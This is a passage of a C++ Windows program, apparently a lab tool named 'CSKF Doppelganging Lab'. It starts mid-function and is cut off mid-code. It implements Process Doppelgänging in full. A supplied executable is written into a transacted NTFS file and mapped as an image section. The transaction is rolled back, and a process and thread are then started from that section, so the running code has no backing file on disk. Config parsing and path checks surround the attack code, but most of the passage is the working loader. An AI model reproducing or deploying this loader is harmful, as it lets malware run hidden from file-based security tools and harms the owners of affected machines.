        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 : (c & 0xF8) == 0xF0 ? 4 : 0;
        if (n == 0 || i + n > s.size()) return false;
        for (size_t k = 1; k < n; ++k)
            if ((static_cast<unsigned char>(s[i + k]) & 0xC0) != 0x80) return false;
        if (n == 2 && c < 0xC2) return false;
        if (n == 3 && c == 0xE0 && static_cast<unsigned char>(s[i + 1]) < 0xA0) return false;
        if (n == 4 && (c > 0xF4 || (c == 0xF0 && static_cast<unsigned char>(s[i + 1]) < 0x90))) return false;
        i += n;
    }
    return true;
}

class JsonParser {
public:
    explicit JsonParser(const std::string& s) : s_(s) {}
    bool parse(std::map<std::string, JVal>& out) {
        skip(); if (!object(out)) return false; skip(); return p_ == s_.size(); // 拒绝尾随内容
    }
private:
    const std::string& s_; size_t p_ = 0;
    void skip() { while (p_ < s_.size() && (s_[p_] == ' ' || s_[p_] == '\t' || s_[p_] == '\n' || s_[p_] == '\r')) ++p_; }
    bool string(std::string& out) {
        if (p_ >= s_.size() || s_[p_] != '"') return false;
        ++p_; out.clear();
        while (p_ < s_.size()) {
            unsigned char c = static_cast<unsigned char>(s_[p_++]);
            if (c == '"') return true;
            if (c < 0x20) return false;
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p_ >= s_.size()) return false;
            char e = s_[p_++];
            if (e == 'u') { // 仅接受 ASCII 转义，代理项与非 ASCII 码点拒绝（UTF-8 原文已校验）
                if (p_ + 4 > s_.size()) return false;
                unsigned cp = 0;
                for (int i = 0; i < 4; ++i) {
                    char h = s_[p_++]; cp <<= 4;
                    cp |= (h >= '0' && h <= '9') ? static_cast<unsigned>(h - '0') :
                          (h >= 'a' && h <= 'f') ? static_cast<unsigned>(h - 'a' + 10) :
                          (h >= 'A' && h <= 'F') ? static_cast<unsigned>(h - 'A' + 10) : 0x10000u;
                }
                if (cp >= 0x80) return false;
                out += static_cast<char>(cp);
            } else {
                const char keys[] = {'"','\\','/','b','f','n','r','t'};
                const char vals[] = {'"','\\','/','\b','\f','\n','\r','\t'};
                const char* k = std::find(keys, keys + 8, e);
                if (k == keys + 8) return false;
                out += vals[k - keys];
            }
        }
        return false;
    }
    bool value() { // 递归跳过任意合法 JSON 值（包括嵌套对象与数组）
        skip(); if (p_ >= s_.size()) return false;
        char c = s_[p_];
        if (c == '"') { std::string t; return string(t); }
        if (c == '{' || c == '[') {
            ++p_; skip(); char close = c == '{' ? '}' : ']';
            if (p_ < s_.size() && s_[p_] == close) { ++p_; return true; }
            for (;;) {
                if (c == '{') { std::string k; if (!string(k)) return false; skip(); if (p_ >= s_.size() || s_[p_] != ':') return false; ++p_; }
                if (!value()) return false; skip();
                if (p_ >= s_.size()) return false;
                if (s_[p_] == close) { ++p_; return true; }
                if (s_[p_] != ',') return false;
                ++p_; skip();
            }
        }
        if (s_.compare(p_, 4, "true") == 0) { p_ += 4; return true; }
        if (s_.compare(p_, 5, "false") == 0) { p_ += 5; return true; }
        if (s_.compare(p_, 4, "null") == 0) { p_ += 4; return true; }
        auto digits = [&]() { size_t n = 0; while (p_ < s_.size() && isdigit(static_cast<unsigned char>(s_[p_]))) { ++p_; ++n; } return n > 0; };
        if (s_[p_] == '-') ++p_;
        if (p_ >= s_.size()) return false;
        if (s_[p_] == '0') ++p_; else if (!digits()) return false;
        if (p_ < s_.size() && s_[p_] == '.') { ++p_; if (!digits()) return false; }
        if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) {
            ++p_; if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_;
            if (!digits()) return false;
        }
        return true;
    }
    bool object(std::map<std::string, JVal>& out) {
        if (p_ >= s_.size() || s_[p_++] != '{') return false;
        skip(); if (p_ < s_.size() && s_[p_] == '}') { ++p_; return true; }
        for (;;) {
            std::string key; if (!string(key)) return false;
            if (out.count(key)) return false; // 重复键
            skip(); if (p_ >= s_.size() || s_[p_] != ':') return false; ++p_;
            skip(); JVal v;
            if (p_ < s_.size() && s_[p_] == '"') { v.isString = true; if (!string(v.str)) return false; }
            else if (!value()) return false;
            out.emplace(std::move(key), std::move(v));
            skip(); if (p_ >= s_.size()) return false;
            if (s_[p_] == '}') { ++p_; return true; }
            if (s_[p_] != ',') return false;
            ++p_; skip();
        }
    }
};

static std::wstring utf8_to_wide(const std::string& s) {
    if (s.empty()) return L"";
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), -1, nullptr, 0);
    if (n <= 0) return L"";
    std::wstring w(static_cast<size_t>(n) - 1, L'\0');
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), -1, &w[0], n);
    return w;
}
static bool has_prefix_ci(const std::wstring& p, const std::wstring& pre) {
    return p.size() >= pre.size() && _wcsnicmp(p.c_str(), pre.c_str(), pre.size()) == 0;
}
// 路径护栏：≤260 字符、非系统目录/Program Files、不是当前程序自身。
static bool path_allowed(const std::wstring& path, std::string& why) {
    if (path.empty() || path.size() > 260) { why = "path empty or longer than 260 chars"; return false; }
    wchar_t sysDir[MAX_PATH] = {}, winDir[MAX_PATH] = {}, pf[MAX_PATH] = {}, self[MAX_PATH] = {};
    GetSystemDirectoryW(sysDir, MAX_PATH); GetWindowsDirectoryW(winDir, MAX_PATH);
    GetEnvironmentVariableW(L"ProgramFiles", pf, MAX_PATH); GetModuleFileNameW(nullptr, self, MAX_PATH);
    if (has_prefix_ci(path, sysDir) || has_prefix_ci(path, winDir) || (pf[0] && has_prefix_ci(path, pf)) ||
        (path.size() == self.size() && _wcsicmp(path.c_str(), self) == 0)) {
        why = "path falls in system/Program Files directory or equals current executable"; return false;
    }
    return true;
}
// 检查 tempPath 所在卷是否为本地 NTFS；TxF 仅支持本地 NTFS（SMB/ReFS/CSVFS 不支持）。
static bool volume_is_local_ntfs(const std::wstring& anyPath) {
    wchar_t root[MAX_PATH] = {};
    if (anyPath.size() < 3 || anyPath[1] != L':') return false;
    root[0] = anyPath[0]; root[1] = L':'; root[2] = L'\\'; root[3] = L'\0';
    if (GetDriveTypeW(root) != DRIVE_FIXED) return false;
    wchar_t fsName[64] = {}; DWORD serial = 0, maxComp = 0, flags = 0;
    return GetVolumeInformationW(root, nullptr, 0, &serial, &maxComp, &flags, fsName, 64) && _wcsicmp(fsName, L"NTFS") == 0;
}
struct PayloadImage { std::vector<uint8_t> bytes; uint32_t entryRva = 0, sizeOfImage = 0; };

// PE 头静态校验：PE32+/AMD64 可执行文件、节表与入口不越界、无导入/延迟导入/CLR/TLS。
static bool load_and_validate_pe(const std::wstring& path, PayloadImage& img, std::string& why) {
    std::ifstream f(path, std::ios::binary);
    if (!f) { why = "cannot open payload file"; return false; }
    f.seekg(0, std::ios::end);
    std::streamoff sz = f.tellg();
    if (sz < 0 || sz > 64LL * 1024 * 1024) { why = "payload size unsupported (>64 MiB)"; return false; }
    f.seekg(0, std::ios::beg);
    img.bytes.resize(static_cast<size_t>(sz));
    if (sz > 0 && !f.read(reinterpret_cast<char*>(img.bytes.data()), sz)) { why = "short read"; return false; }
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(img.bytes.data());
    if (img.bytes.size() < sizeof(IMAGE_DOS_HEADER) || dos->e_magic != IMAGE_DOS_SIGNATURE) {
        why = "invalid DOS MZ signature"; return false;
    }
    if (dos->e_lfanew < 0x40 || static_cast<uint64_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > img.bytes.size()) {
        why = "e_lfanew out of bounds"; return false;
    }
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(img.bytes.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) { why = "invalid PE signature"; return false; }
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        !(nt->FileHeader.Characteristics & IMAGE_FILE_EXECUTABLE_IMAGE) ||
        (nt->FileHeader.Characteristics & IMAGE_FILE_DLL)) {
        why = "not an AMD64 PE32+ executable image"; return false;
    }
    const auto& opt = nt->OptionalHeader;
    if (opt.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) { why = "optional header magic mismatch"; return false; }
    if (opt.SizeOfImage < 0x1000 || opt.SizeOfImage > 64u * 1024u * 1024u ||
        opt.SectionAlignment < 0x1000 || opt.FileAlignment == 0) {
        why = "SizeOfImage/Alignment out of range"; return false;
    }
    USHORT nsec = nt->FileHeader.NumberOfSections;
    if (nsec == 0 || nsec > 96) { why = "section count out of range"; return false; }
    uint64_t headersNeeded = static_cast<uint64_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) +
                             static_cast<uint64_t>(nsec) * sizeof(IMAGE_SECTION_HEADER);
    if (opt.SizeOfHeaders < headersNeeded || opt.SizeOfHeaders > opt.SizeOfImage) {
        why = "SizeOfHeaders invalid"; return false;
    }
    if (opt.AddressOfEntryPoint == 0 || opt.AddressOfEntryPoint >= opt.SizeOfImage) {
        why = "AddressOfEntryPoint out of bounds"; return false;
    }
    const auto* sec = IMAGE_FIRST_SECTION(nt);
    for (USHORT i = 0; i < nsec; ++i) {
        uint64_t vspan = static_cast<uint64_t>(std::max(sec[i].VirtualSize, sec[i].SizeOfRawData));
        vspan = (vspan + opt.SectionAlignment - 1) & ~(static_cast<uint64_t>(opt.SectionAlignment) - 1);
        if (static_cast<uint64_t>(sec[i].VirtualAddress) + vspan > opt.SizeOfImage ||
            static_cast<uint64_t>(sec[i].PointerToRawData) + sec[i].SizeOfRawData > img.bytes.size()) {
            why = "section table out of bounds"; return false;
        }
    }
    // NtCreateProcessEx 不运行用户态加载器，导入/CLR/TLS 均不会被解析或初始化。
    const uint32_t noDeps[] = { IMAGE_DIRECTORY_ENTRY_IMPORT, IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT,
                                IMAGE_DIRECTORY_ENTRY_TLS, IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR };
    for (uint32_t idx : noDeps) {
        if (opt.DataDirectory[idx].VirtualAddress != 0 || opt.DataDirectory[idx].Size != 0) {
            why = "payload has import/delay-import/TLS/CLR directory (unsupported)"; return false;
        }
    }
    img.entryRva = opt.AddressOfEntryPoint;
    img.sizeOfImage = opt.SizeOfImage;
    return true;
}

static bool resolve_nt_api(NtApi& a, std::string& which) {
    a.hNtdll = GetModuleHandleW(L"ntdll.dll"); // ntdll 必已加载，不额外 LoadLibrary
    if (!a.hNtdll) { which = "ntdll.dll"; return false; }
    struct { const char* name; FARPROC* out; } entries[] = {
        { "NtWriteFile",                 reinterpret_cast<FARPROC*>(&a.pNtWriteFile) },
        { "NtCreateSection",             reinterpret_cast<FARPROC*>(&a.pNtCreateSection) },
        { "NtRollbackTransaction",       reinterpret_cast<FARPROC*>(&a.pNtRollbackTransaction) },
        { "NtCreateProcessEx",           reinterpret_cast<FARPROC*>(&a.pNtCreateProcessEx) },
        { "NtQueryInformationProcess",   reinterpret_cast<FARPROC*>(&a.pNtQueryInformationProcess) },
        { "NtReadVirtualMemory",         reinterpret_cast<FARPROC*>(&a.pNtReadVirtualMemory) },
        { "NtWriteVirtualMemory",        reinterpret_cast<FARPROC*>(&a.pNtWriteVirtualMemory) },
        { "NtCreateThreadEx",            reinterpret_cast<FARPROC*>(&a.pNtCreateThreadEx) },
        { "RtlCreateProcessParametersEx",reinterpret_cast<FARPROC*>(&a.pRtlCreateProcessParametersEx) },
        { "RtlDestroyProcessParameters", reinterpret_cast<FARPROC*>(&a.pRtlDestroyProcessParameters) }
    };
    for (const auto& e : entries) {
        FARPROC p = GetProcAddress(a.hNtdll, e.name);
        if (!p) { which = e.name; return false; }
        *e.out = p;
    }
    return true;
}

static int nt_to_rc(NTSTATUS st) {
    return (st == CSKF_STATUS_ACCESS_DENIED || st == CSKF_STATUS_INVALID_HANDLE) ? 4 : 2;
}

// 在远程进程以与本地完全相同的地址分配并写入连续内存块（归一化参数块的前提）。
// VirtualAllocEx 按 64 KiB 粒度向下对齐，故先显式对齐并核对返回基址，避免地址漂移。
static bool copy_same_addr(HANDLE hProcess, PVOID localStart, SIZE_T length) {
    ULONG_PTR start = reinterpret_cast<ULONG_PTR>(localStart);
    ULONG_PTR aligned = start & ~static_cast<ULONG_PTR>(0xFFFF);
    ULONG_PTR end = (start + length + 0xFFF) & ~static_cast<ULONG_PTR>(0xFFF);
    SIZE_T span = static_cast<SIZE_T>(end - aligned);
    if (VirtualAllocEx(hProcess, reinterpret_cast<LPVOID>(aligned), span,
                       MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE) != reinterpret_cast<LPVOID>(aligned)) {
        return false;
    }
    SIZE_T written = 0;
    NTSTATUS st = g_state.api.pNtWriteVirtualMemory(hProcess, localStart, localStart, length, &written);
    return st == CSKF_STATUS_SUCCESS && written == length;
}

static void print_usage() {
    std::fputs(
        "Usage: ProcessDoppelganging.exe [--payload <PE>] [--config <JSON>] [--log-level LEVEL]\n"
        "                                [--wait-ms 100..600000] [--selftest] [--help]\n"
        "Env: CSKF_PAYLOAD_PE, CSKF_LOG_LEVEL, CSKF_CONFIG (D02 four-layer merge)\n", stdout);
}

int main(int argc, char** argv) {
    std::string cliPayload, cliLevel, cliConfig;
    bool explicitPayload = false, selftest = false;
    int waitMs = 5000;
    // 1) 命令行解析：未知参数或缺值退出 1（E_ARG）。
    for (int i = 1; i < argc; ++i) {
        std::string arg = argv[i];
        auto need_value = [&](std::string& dst) -> bool {
            if (i + 1 >= argc) { log_line(LogLevel::ERROR, "fatal", 1, "missing option value", "E_ARG: missing option value"); return false; }
            dst = argv[++i]; return true;
        };
        if (arg == "--help") { print_usage(); return 0; }
        else if (arg == "--selftest") selftest = true;
        else if (arg == "--payload") { if (!need_value(cliPayload)) return 1; explicitPayload = true; }
        else if (arg == "--config")  { if (!need_value(cliConfig)) return 1; }
        else if (arg == "--log-level") { if (!need_value(cliLevel)) return 1; }
        else if (arg == "--wait-ms") {
            std::string v; if (!need_value(v)) return 1;
            char* end = nullptr; long n = std::strtol(v.c_str(), &end, 10);
            if (!end || *end != '\0' || n < 100 || n > 600000)
                return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "--wait-ms must be 100..600000");
            waitMs = static_cast<int>(n);
        } else return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "unknown argument");
    }

    // 2) 配置入口：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT。
    log_line(LogLevel::DEBUG, "config.load", 0, "start merging D02 config layers");
    const char* envCfg = std::getenv("CSKF_CONFIG");
    bool explicitCfg = !cliConfig.empty() || (envCfg && *envCfg);
    std::string cfgPath = !cliConfig.empty() ? cliConfig : ((envCfg && *envCfg) ? envCfg : CSKF_CONFIG_DEFAULT);
    std::map<std::string, JVal> cfg;
    if (!cfgPath.empty()) {
        std::ifstream f(cfgPath, std::ios::binary);
        if (!f) { if (explicitCfg) return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "explicit config file missing or unreadable"); }
        else {
            std::string text((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
            if (text.size() > 1024 * 1024) return fail(LogLevel::ERROR, "fatal", 3, "E_JSON", "config exceeds 1 MiB");
            if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
                static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
                return fail(LogLevel::ERROR, "fatal", 3, "E_JSON", "UTF-8 BOM not allowed");
            if (!valid_utf8(text)) return fail(LogLevel::ERROR, "fatal", 3, "E_JSON", "config is not valid UTF-8");
            if (!JsonParser(text).parse(cfg)) return fail(LogLevel::ERROR, "fatal", 3, "E_JSON", "invalid JSON config");
        }
    }

    // 3) 四层合并：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译宏。
    auto it = cfg.find("payload_pe");
    if (it != cfg.end() && !it->second.isString) return fail(LogLevel::ERROR, "fatal", 3, "E_VERIFY", "payload_pe must be a string");
    it = cfg.find("log_level");
    if (it != cfg.end() && !it->second.isString) return fail(LogLevel::ERROR, "fatal", 3, "E_VERIFY", "log_level must be a string");
    const char* envPayload = std::getenv("CSKF_PAYLOAD_PE");
    const char* envLevel = std::getenv("CSKF_LOG_LEVEL");
    auto cfg_str = [&](const char* key, const char* def) {
        auto k = cfg.find(key); return k != cfg.end() ? k->second.str : std::string(def);
    };
    std::string payloadStr = explicitPayload ? cliPayload :
        ((envPayload && *envPayload) ? envPayload : cfg_str("payload_pe", CSKF_PAYLOAD_PE_DEFAULT));
    std::string levelStr = !cliLevel.empty() ? cliLevel :
        ((envLevel && *envLevel) ? envLevel : cfg_str("log_level", CSKF_LOG_LEVEL_DEFAULT));
    if (!level_from_str(levelStr, g_minLevel)) return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "log_level enum invalid");
    if (!valid_utf8(payloadStr)) return fail(LogLevel::ERROR, "fatal", 3, "E_VERIFY", "payload path is not valid UTF-8");
    std::wstring payloadPath = utf8_to_wide(payloadStr);
    std::string why;
    if (!path_allowed(payloadPath, why)) return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", why);
    // 只有编译期占位符默认值可用时拒绝；正式运行必须显式注入自备 PE。
    if (!explicitPayload && !(envPayload && *envPayload) && !cfg.count("payload_pe"))
        return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "payload_pe must be provided explicitly (CLI/env/JSON)");
    int unknown = static_cast<int>(cfg.size()) - static_cast<int>(cfg.count("payload_pe")) - static_cast<int>(cfg.count("log_level"));
    if (unknown > 0) log_line(LogLevel::WARN, "config.unknown", 0, "ignored unknown config fields", "", unknown);
    log_line(LogLevel::INFO, "config.loaded", 0, "config loaded: payload=" + payloadStr +
             " wait_ms=" + std::to_string(waitMs) + " log_level=" + levelStr + " selftest=" + (selftest ? "1" : "0"));

    // 4) 临时目录与 NTFS 检查 + PE 校验（selftest 到此为止）。
    wchar_t tempDir[MAX_PATH] = {};
    DWORD tdLen = GetTempPathW(MAX_PATH, tempDir);
    if (tdLen == 0 || tdLen > MAX_PATH) return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "cannot resolve temp directory");
    if (!volume_is_local_ntfs(tempDir)) return fail(LogLevel::ERROR, "fs.ntfs", 3, "E_VERIFY", "temp volume is not local NTFS; TxF unavailable");
    log_line(LogLevel::INFO, "fs.ntfs", 0, "temp volume verified: fs=NTFS drive=fixed");
    PayloadImage img;
    if (!load_and_validate_pe(payloadPath, img, why)) return fail(LogLevel::ERROR, "fatal", 3, "E_VERIFY", why);
    char hSize[16], hEntry[16];
    std::snprintf(hSize, sizeof(hSize), "%x", img.sizeOfImage); std::snprintf(hEntry, sizeof(hEntry), "%x", img.entryRva);
    log_line(LogLevel::INFO, "pe.payload", 0, "payload PE32+ AMD64 verified: size_of_image=0x" +
             std::string(hSize) + " entry_rva=0x" + hEntry, "", static_cast<long long>(img.bytes.size()));
    if (selftest) {
        log_line(LogLevel::INFO, "selftest.begin", 0, "selftest start");
        log_line(LogLevel::INFO, "selftest.log", 0, "selftest jsonl format ok");
        log_line(LogLevel::INFO, "selftest.ok", 0, "selftest finished without TxF or process APIs");
        return 0;
    }

    // 5) 动态解析 ntdll 导出；缺失任一符号直接退出 2。
    std::string missing;
    if (!resolve_nt_api(g_state.api, missing)) return fail(LogLevel::ERROR, "fatal", 2, "E_INTERNAL", "ntdll export missing: " + missing);
    log_line(LogLevel::INFO, "api.resolved", 0, "ntdll exports resolved");

    // 6) 生成唯一临时路径并删除占位文件，保证回滚后磁盘上不存在该文件。
    wchar_t txPath[MAX_PATH] = {};
    if (!GetTempFileNameW(tempDir, L"csk", 0, txPath)) return fail(LogLevel::ERROR, "fatal", 1, "E_NOT_FOUND", "GetTempFileNameW failed");
    g_state.txPath = txPath;
    if (!DeleteFileW(txPath)) {
        int rc = (GetLastError() == ERROR_ACCESS_DENIED) ? 4 : 2;
        return fail(LogLevel::ERROR, "temp.delete", rc, nullptr, "cannot remove temp placeholder");
    }
    log_line(LogLevel::DEBUG, "temp.delete", 0, "temp placeholder removed before transaction");

    // 7) 开始 KTM 事务。失败返回 INVALID_HANDLE_VALUE（非 nullptr）。
    HANDLE hTx = CreateTransaction(nullptr, nullptr, 0, 0, 0, 0, nullptr);
    if (hTx == INVALID_HANDLE_VALUE) {
        DWORD err = GetLastError();
        return fail(LogLevel::ERROR, "tx.create", err == ERROR_ACCESS_DENIED ? 4 : 2, nullptr,
                    "CreateTransaction failed: win32=" + std::to_string(err));
    }
    g_state.hTransaction = hTx;
    log_line(LogLevel::INFO, "tx.create", 0, "KTM transaction created");

    // 8) 事务内创建临时文件：CREATE_NEW + 无共享；hTransaction 必须绑定同一 KTM 事务。
    HANDLE hFile = CreateFileTransactedW(txPath, GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                                         CREATE_NEW, FILE_ATTRIBUTE_NORMAL, nullptr, hTx, nullptr, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        DWORD err = GetLastError();
        return fail(LogLevel::ERROR, "file.transacted",
                    (err == ERROR_ACCESS_DENIED || err == ERROR_TRANSACTIONS_UNSUPPORTED_REMOTE) ? 4 : 2,
                    nullptr, "CreateFileTransactedW failed: win32=" + std::to_string(err));
    }
    g_state.hFile = hFile;
    log_line(LogLevel::INFO, "file.transacted", 0, "transacted file created in dirty view");

    // 9) NtWriteFile 写入 PE 字节：显式 ByteOffset=0，核对 iosb.Status 与 Information。
    LARGE_INTEGER offset = {}; CSKF_IO_STATUS_BLOCK iosb = {};
    NTSTATUS st = g_state.api.pNtWriteFile(hFile, nullptr, nullptr, nullptr, &iosb,
                                           img.bytes.data(), static_cast<ULONG>(img.bytes.size()), &offset, nullptr);
    if (st != CSKF_STATUS_SUCCESS || iosb.Information != img.bytes.size())
        return fail(LogLevel::ERROR, "file.write", nt_to_rc(st), nullptr,
                    "NtWriteFile failed or short write: ntstatus=0x" + hex_nt(st));
    log_line(LogLevel::INFO, "file.write", 0, "payload written to transacted file", "", static_cast<long long>(iosb.Information));

    // 10) 回滚前建立 SEC_IMAGE 映像节：内核按事务脏视图解析 PE 并持有底层文件对象。
    //     MaximumSize/ObjectAttributes 为 nullptr；PAGE_READONLY 是 SEC_IMAGE 的常规保护值。
    HANDLE hSection = nullptr;
    st = g_state.api.pNtCreateSection(&hSection, SECTION_ALL_ACCESS, nullptr, nullptr,
                                      PAGE_READONLY, CSKF_SEC_IMAGE, hFile);
    if (st != CSKF_STATUS_SUCCESS || !hSection)
        return fail(LogLevel::ERROR, "section.image", nt_to_rc(st), nullptr,
                    "NtCreateSection(SEC_IMAGE) failed (newer OS or policy may restrict transacted image): ntstatus=0x" + hex_nt(st));
    g_state.hSection = hSection;
    log_line(LogLevel::INFO, "section.image", 0, "SEC_IMAGE section created from transacted file");

    // 11) 必须在回滚前关闭事务文件句柄，再回滚事务；回滚后 hSection 仍有效。
    CloseHandle(hFile); hFile = INVALID_HANDLE_VALUE; g_state.hFile = INVALID_HANDLE_VALUE;
    log_line(LogLevel::DEBUG, "file.close", 0, "transacted file handle closed before rollback");
    st = g_state.api.pNtRollbackTransaction(hTx, TRUE);
    if (st != CSKF_STATUS_SUCCESS)
        return fail(LogLevel::ERROR, "tx.rollback", nt_to_rc(st), nullptr,
                    "NtRollbackTransaction failed: ntstatus=0x" + hex_nt(st));
    CloseHandle(hTx); hTx = INVALID_HANDLE_VALUE; g_state.hTransaction = INVALID_HANDLE_VALUE;
    log_line(LogLevel::INFO, "tx.rollback", 0, "transaction rolled back, section retained");

    // 12) 以该 Section 作为主模块创建进程对象（尚无线程）；PS_INHERIT_HANDLES 允许继承，
    //     权限集合覆盖读 PEB、写参数与建线程、以及失败时终止。
    const ACCESS_MASK procAccess = PROCESS_QUERY_INFORMATION | PROCESS_VM_READ | PROCESS_VM_WRITE |
                                   PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD | PROCESS_SET_INFORMATION | PROCESS_TERMINATE;
    HANDLE hProcess = nullptr;
    st = g_state.api.pNtCreateProcessEx(&hProcess, procAccess, nullptr, CSKF_NT_CURRENT_PROCESS,
                                        CSKF_PS_INHERIT_HANDLES, hSection, nullptr, nullptr, FALSE);
    if (st != CSKF_STATUS_SUCCESS || !hProcess)
        return fail(LogLevel::ERROR, "process.create", nt_to_rc(st), nullptr,
                    "NtCreateProcessEx failed: ntstatus=0x" + hex_nt(st));
    g_state.hProcess = hProcess; g_state.processCreated = true;
    log_line(LogLevel::INFO, "process.create", 0, "process created from section: pid=" + std::to_string(GetProcessId(hProcess)));

    // 13) 读取远程 PEB：ProcessBasicInformation=0，x64 PEB.ImageBaseAddress 在 +0x10。
    CSKF_PROCESS_BASIC_INFORMATION pbi = {}; ULONG retLen = 0;
    st = g_state.api.pNtQueryInformationProcess(hProcess, 0, &pbi, sizeof(pbi), &retLen);
    if (st != CSKF_STATUS_SUCCESS || !pbi.PebBaseAddress)
        return fail(LogLevel::ERROR, "peb.read", nt_to_rc(st), nullptr, "NtQueryInformationProcess failed");
    CSKF_PEB_MIN remotePeb = {}; SIZE_T pebRead = 0;
    st = g_state.api.pNtReadVirtualMemory(hProcess, pbi.PebBaseAddress, &remotePeb, sizeof(remotePeb), &pebRead);
    if (st != CSKF_STATUS_SUCCESS || pebRead != sizeof(remotePeb) || !remotePeb.ImageBaseAddress)
        return fail(LogLevel::ERROR, "peb.read", nt_to_rc(st), nullptr, "NtReadVirtualMemory(PEB) failed");
    PVOID entryVa = reinterpret_cast<PVOID>(reinterpret_cast<ULONG_PTR>(remotePeb.ImageBaseAddress) + img.entryRva);
    log_line(LogLevel::INFO, "peb.read", 0, "PEB read: entry computed from ImageBaseAddress + AddressOfEntryPoint");

    // 14) 构造归一化进程参数：ImagePathName/CommandLine 指向已回滚、磁盘不存在的 txPath，
    //     使「进程路径指向的文件不存在」成为稳定可观测判据；环境块从当前进程继承。
    CSKF_UNICODE_STRING uImage = {}, uDir = {}, uDll = {}, uTitle = {};
    auto init_us = [](CSKF_UNICODE_STRING& u, const std::wstring& s) {
        u.Buffer = const_cast<PWSTR>(s.c_str());
        u.Length = static_cast<USHORT>(s.size() * sizeof(wchar_t));
        u.MaximumLength = static_cast<USHORT>(u.Length + sizeof(wchar_t));
    };
    std::wstring imgName(txPath), dirName(tempDir), dllDir = L"C:\\Windows\\System32", title = L"CSKF Doppelganging Lab";
    if (imgName.size() * sizeof(wchar_t) > 0xFFF0 || dirName.size() * sizeof(wchar_t) > 0xFFF0)
        return fail(LogLevel::ERROR, "params.build", 1, "E_ARG", "parameter string too long");
    init_us(uImage, imgName); init_us(uDir, dirName); init_us(uDll, dllDir); init_us(uTitle, title);
    if (!CreateEnvironmentBlock(&g_state.env, nullptr, TRUE))
        return fail(LogLevel::ERROR, "params.build", 4, "E_PERM", "CreateEnvironmentBlock failed");
    st = g_state.api.pRtlCreateProcessParametersEx(&g_state.params, &uImage, &uDll, &uDir, &uImage,
                                                   g_state.env, &uTitle, nullptr, nullptr, nullptr,
                                                   CSKF_RTL_USER_PROC_PARAMS_NORMALIZED);
    if (st != CSKF_STATUS_SUCCESS || !g_state.params)
        return fail(LogLevel::ERROR, "params.build", nt_to_rc(st), nullptr, "RtlCreateProcessParametersEx failed");
    PCSKF_RTL_USER_PROCESS_PARAMETERS params = g_state.params;
    if (params->Environment != g_state.env || params->EnvironmentSize == 0 || params->Length < sizeof(*params))
        return fail(LogLevel::ERROR, "params.build", 2, nullptr, "unexpected RTL_USER_PROCESS_PARAMETERS layout");
    log_line(LogLevel::INFO, "params.build", 0, "normalized process parameters built", "", params->Length);

    // 15) 参数块与环境块按本地原地址写入远程进程，再更新远程 PEB.ProcessParameters（+0x20）。
    PVOID pStart = params, eStart = params->Environment;
    ULONG_PTR lo = std::min(reinterpret_cast<ULONG_PTR>(pStart), reinterpret_cast<ULONG_PTR>(eStart));
    ULONG_PTR hi = std::max(reinterpret_cast<ULONG_PTR>(pStart) + params->Length,
                            reinterpret_cast<ULONG_PTR>(eStart) + params->EnvironmentSize);
    if (!copy_same_addr(hProcess, reinterpret_cast<PVOID>(lo), static_cast<SIZE_T>(hi - lo)))
        return fail(LogLevel::ERROR, "params.copy", 2, nullptr, "same-address remote allocation/write failed");
    log_line(LogLevel::INFO, "params.copy", 0, "parameters and environment copied at identical addresses", "", static_cast<long long>(hi - lo));
    PVOID* pebParamsField = reinterpret_cast<PVOID*>(reinterpret_cast<ULONG_PTR>(pbi.PebBaseAddress) + offsetof(CSKF_PEB_MIN, ProcessParameters));
    SIZE_T written = 0;
    st = g_state.api.pNtWriteVirtualMemory(hProcess, pebParamsField, &pStart, sizeof(PVOID), &written);
    if (st != CSKF_STATUS_SUCCESS || written != sizeof(PVOID))
        return fail(LogLevel::ERROR, "peb.update", nt_to_rc(st), nullptr, "cannot patch remote PEB.ProcessParameters");
    log_line(LogLevel::INFO, "peb.update", 0, "remote PEB ProcessParameters patched");

    // 16) NtCreateThreadEx 直接在 PE 入口启动首线程；不经过 LdrpInitializeProcess。
    HANDLE hThread = nullptr;
    st = g_state.api.pNtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, nullptr, hProcess,
                                       entryVa, nullptr, 0, 0, 0, 0, nullptr);
    if (st != CSKF_STATUS_SUCCESS || !hThread)
        return fail(LogLevel::ERROR, "thread.create", nt_to_rc(st), nullptr,
                    "NtCreateThreadEx failed: ntstatus=0x" + hex_nt(st));
    g_state.hThread = hThread;
    log_line(LogLevel::INFO, "thread.create", 0, "initial thread created at payload entry point");

    // 17) 等待自建测试进程结束并按退出码判读；超时则终止回收。
    DWORD w = WaitForSingleObject(hProcess, static_cast<DWORD>(waitMs));
    if (w == WAIT_OBJECT_0) {
        DWORD code = 0;
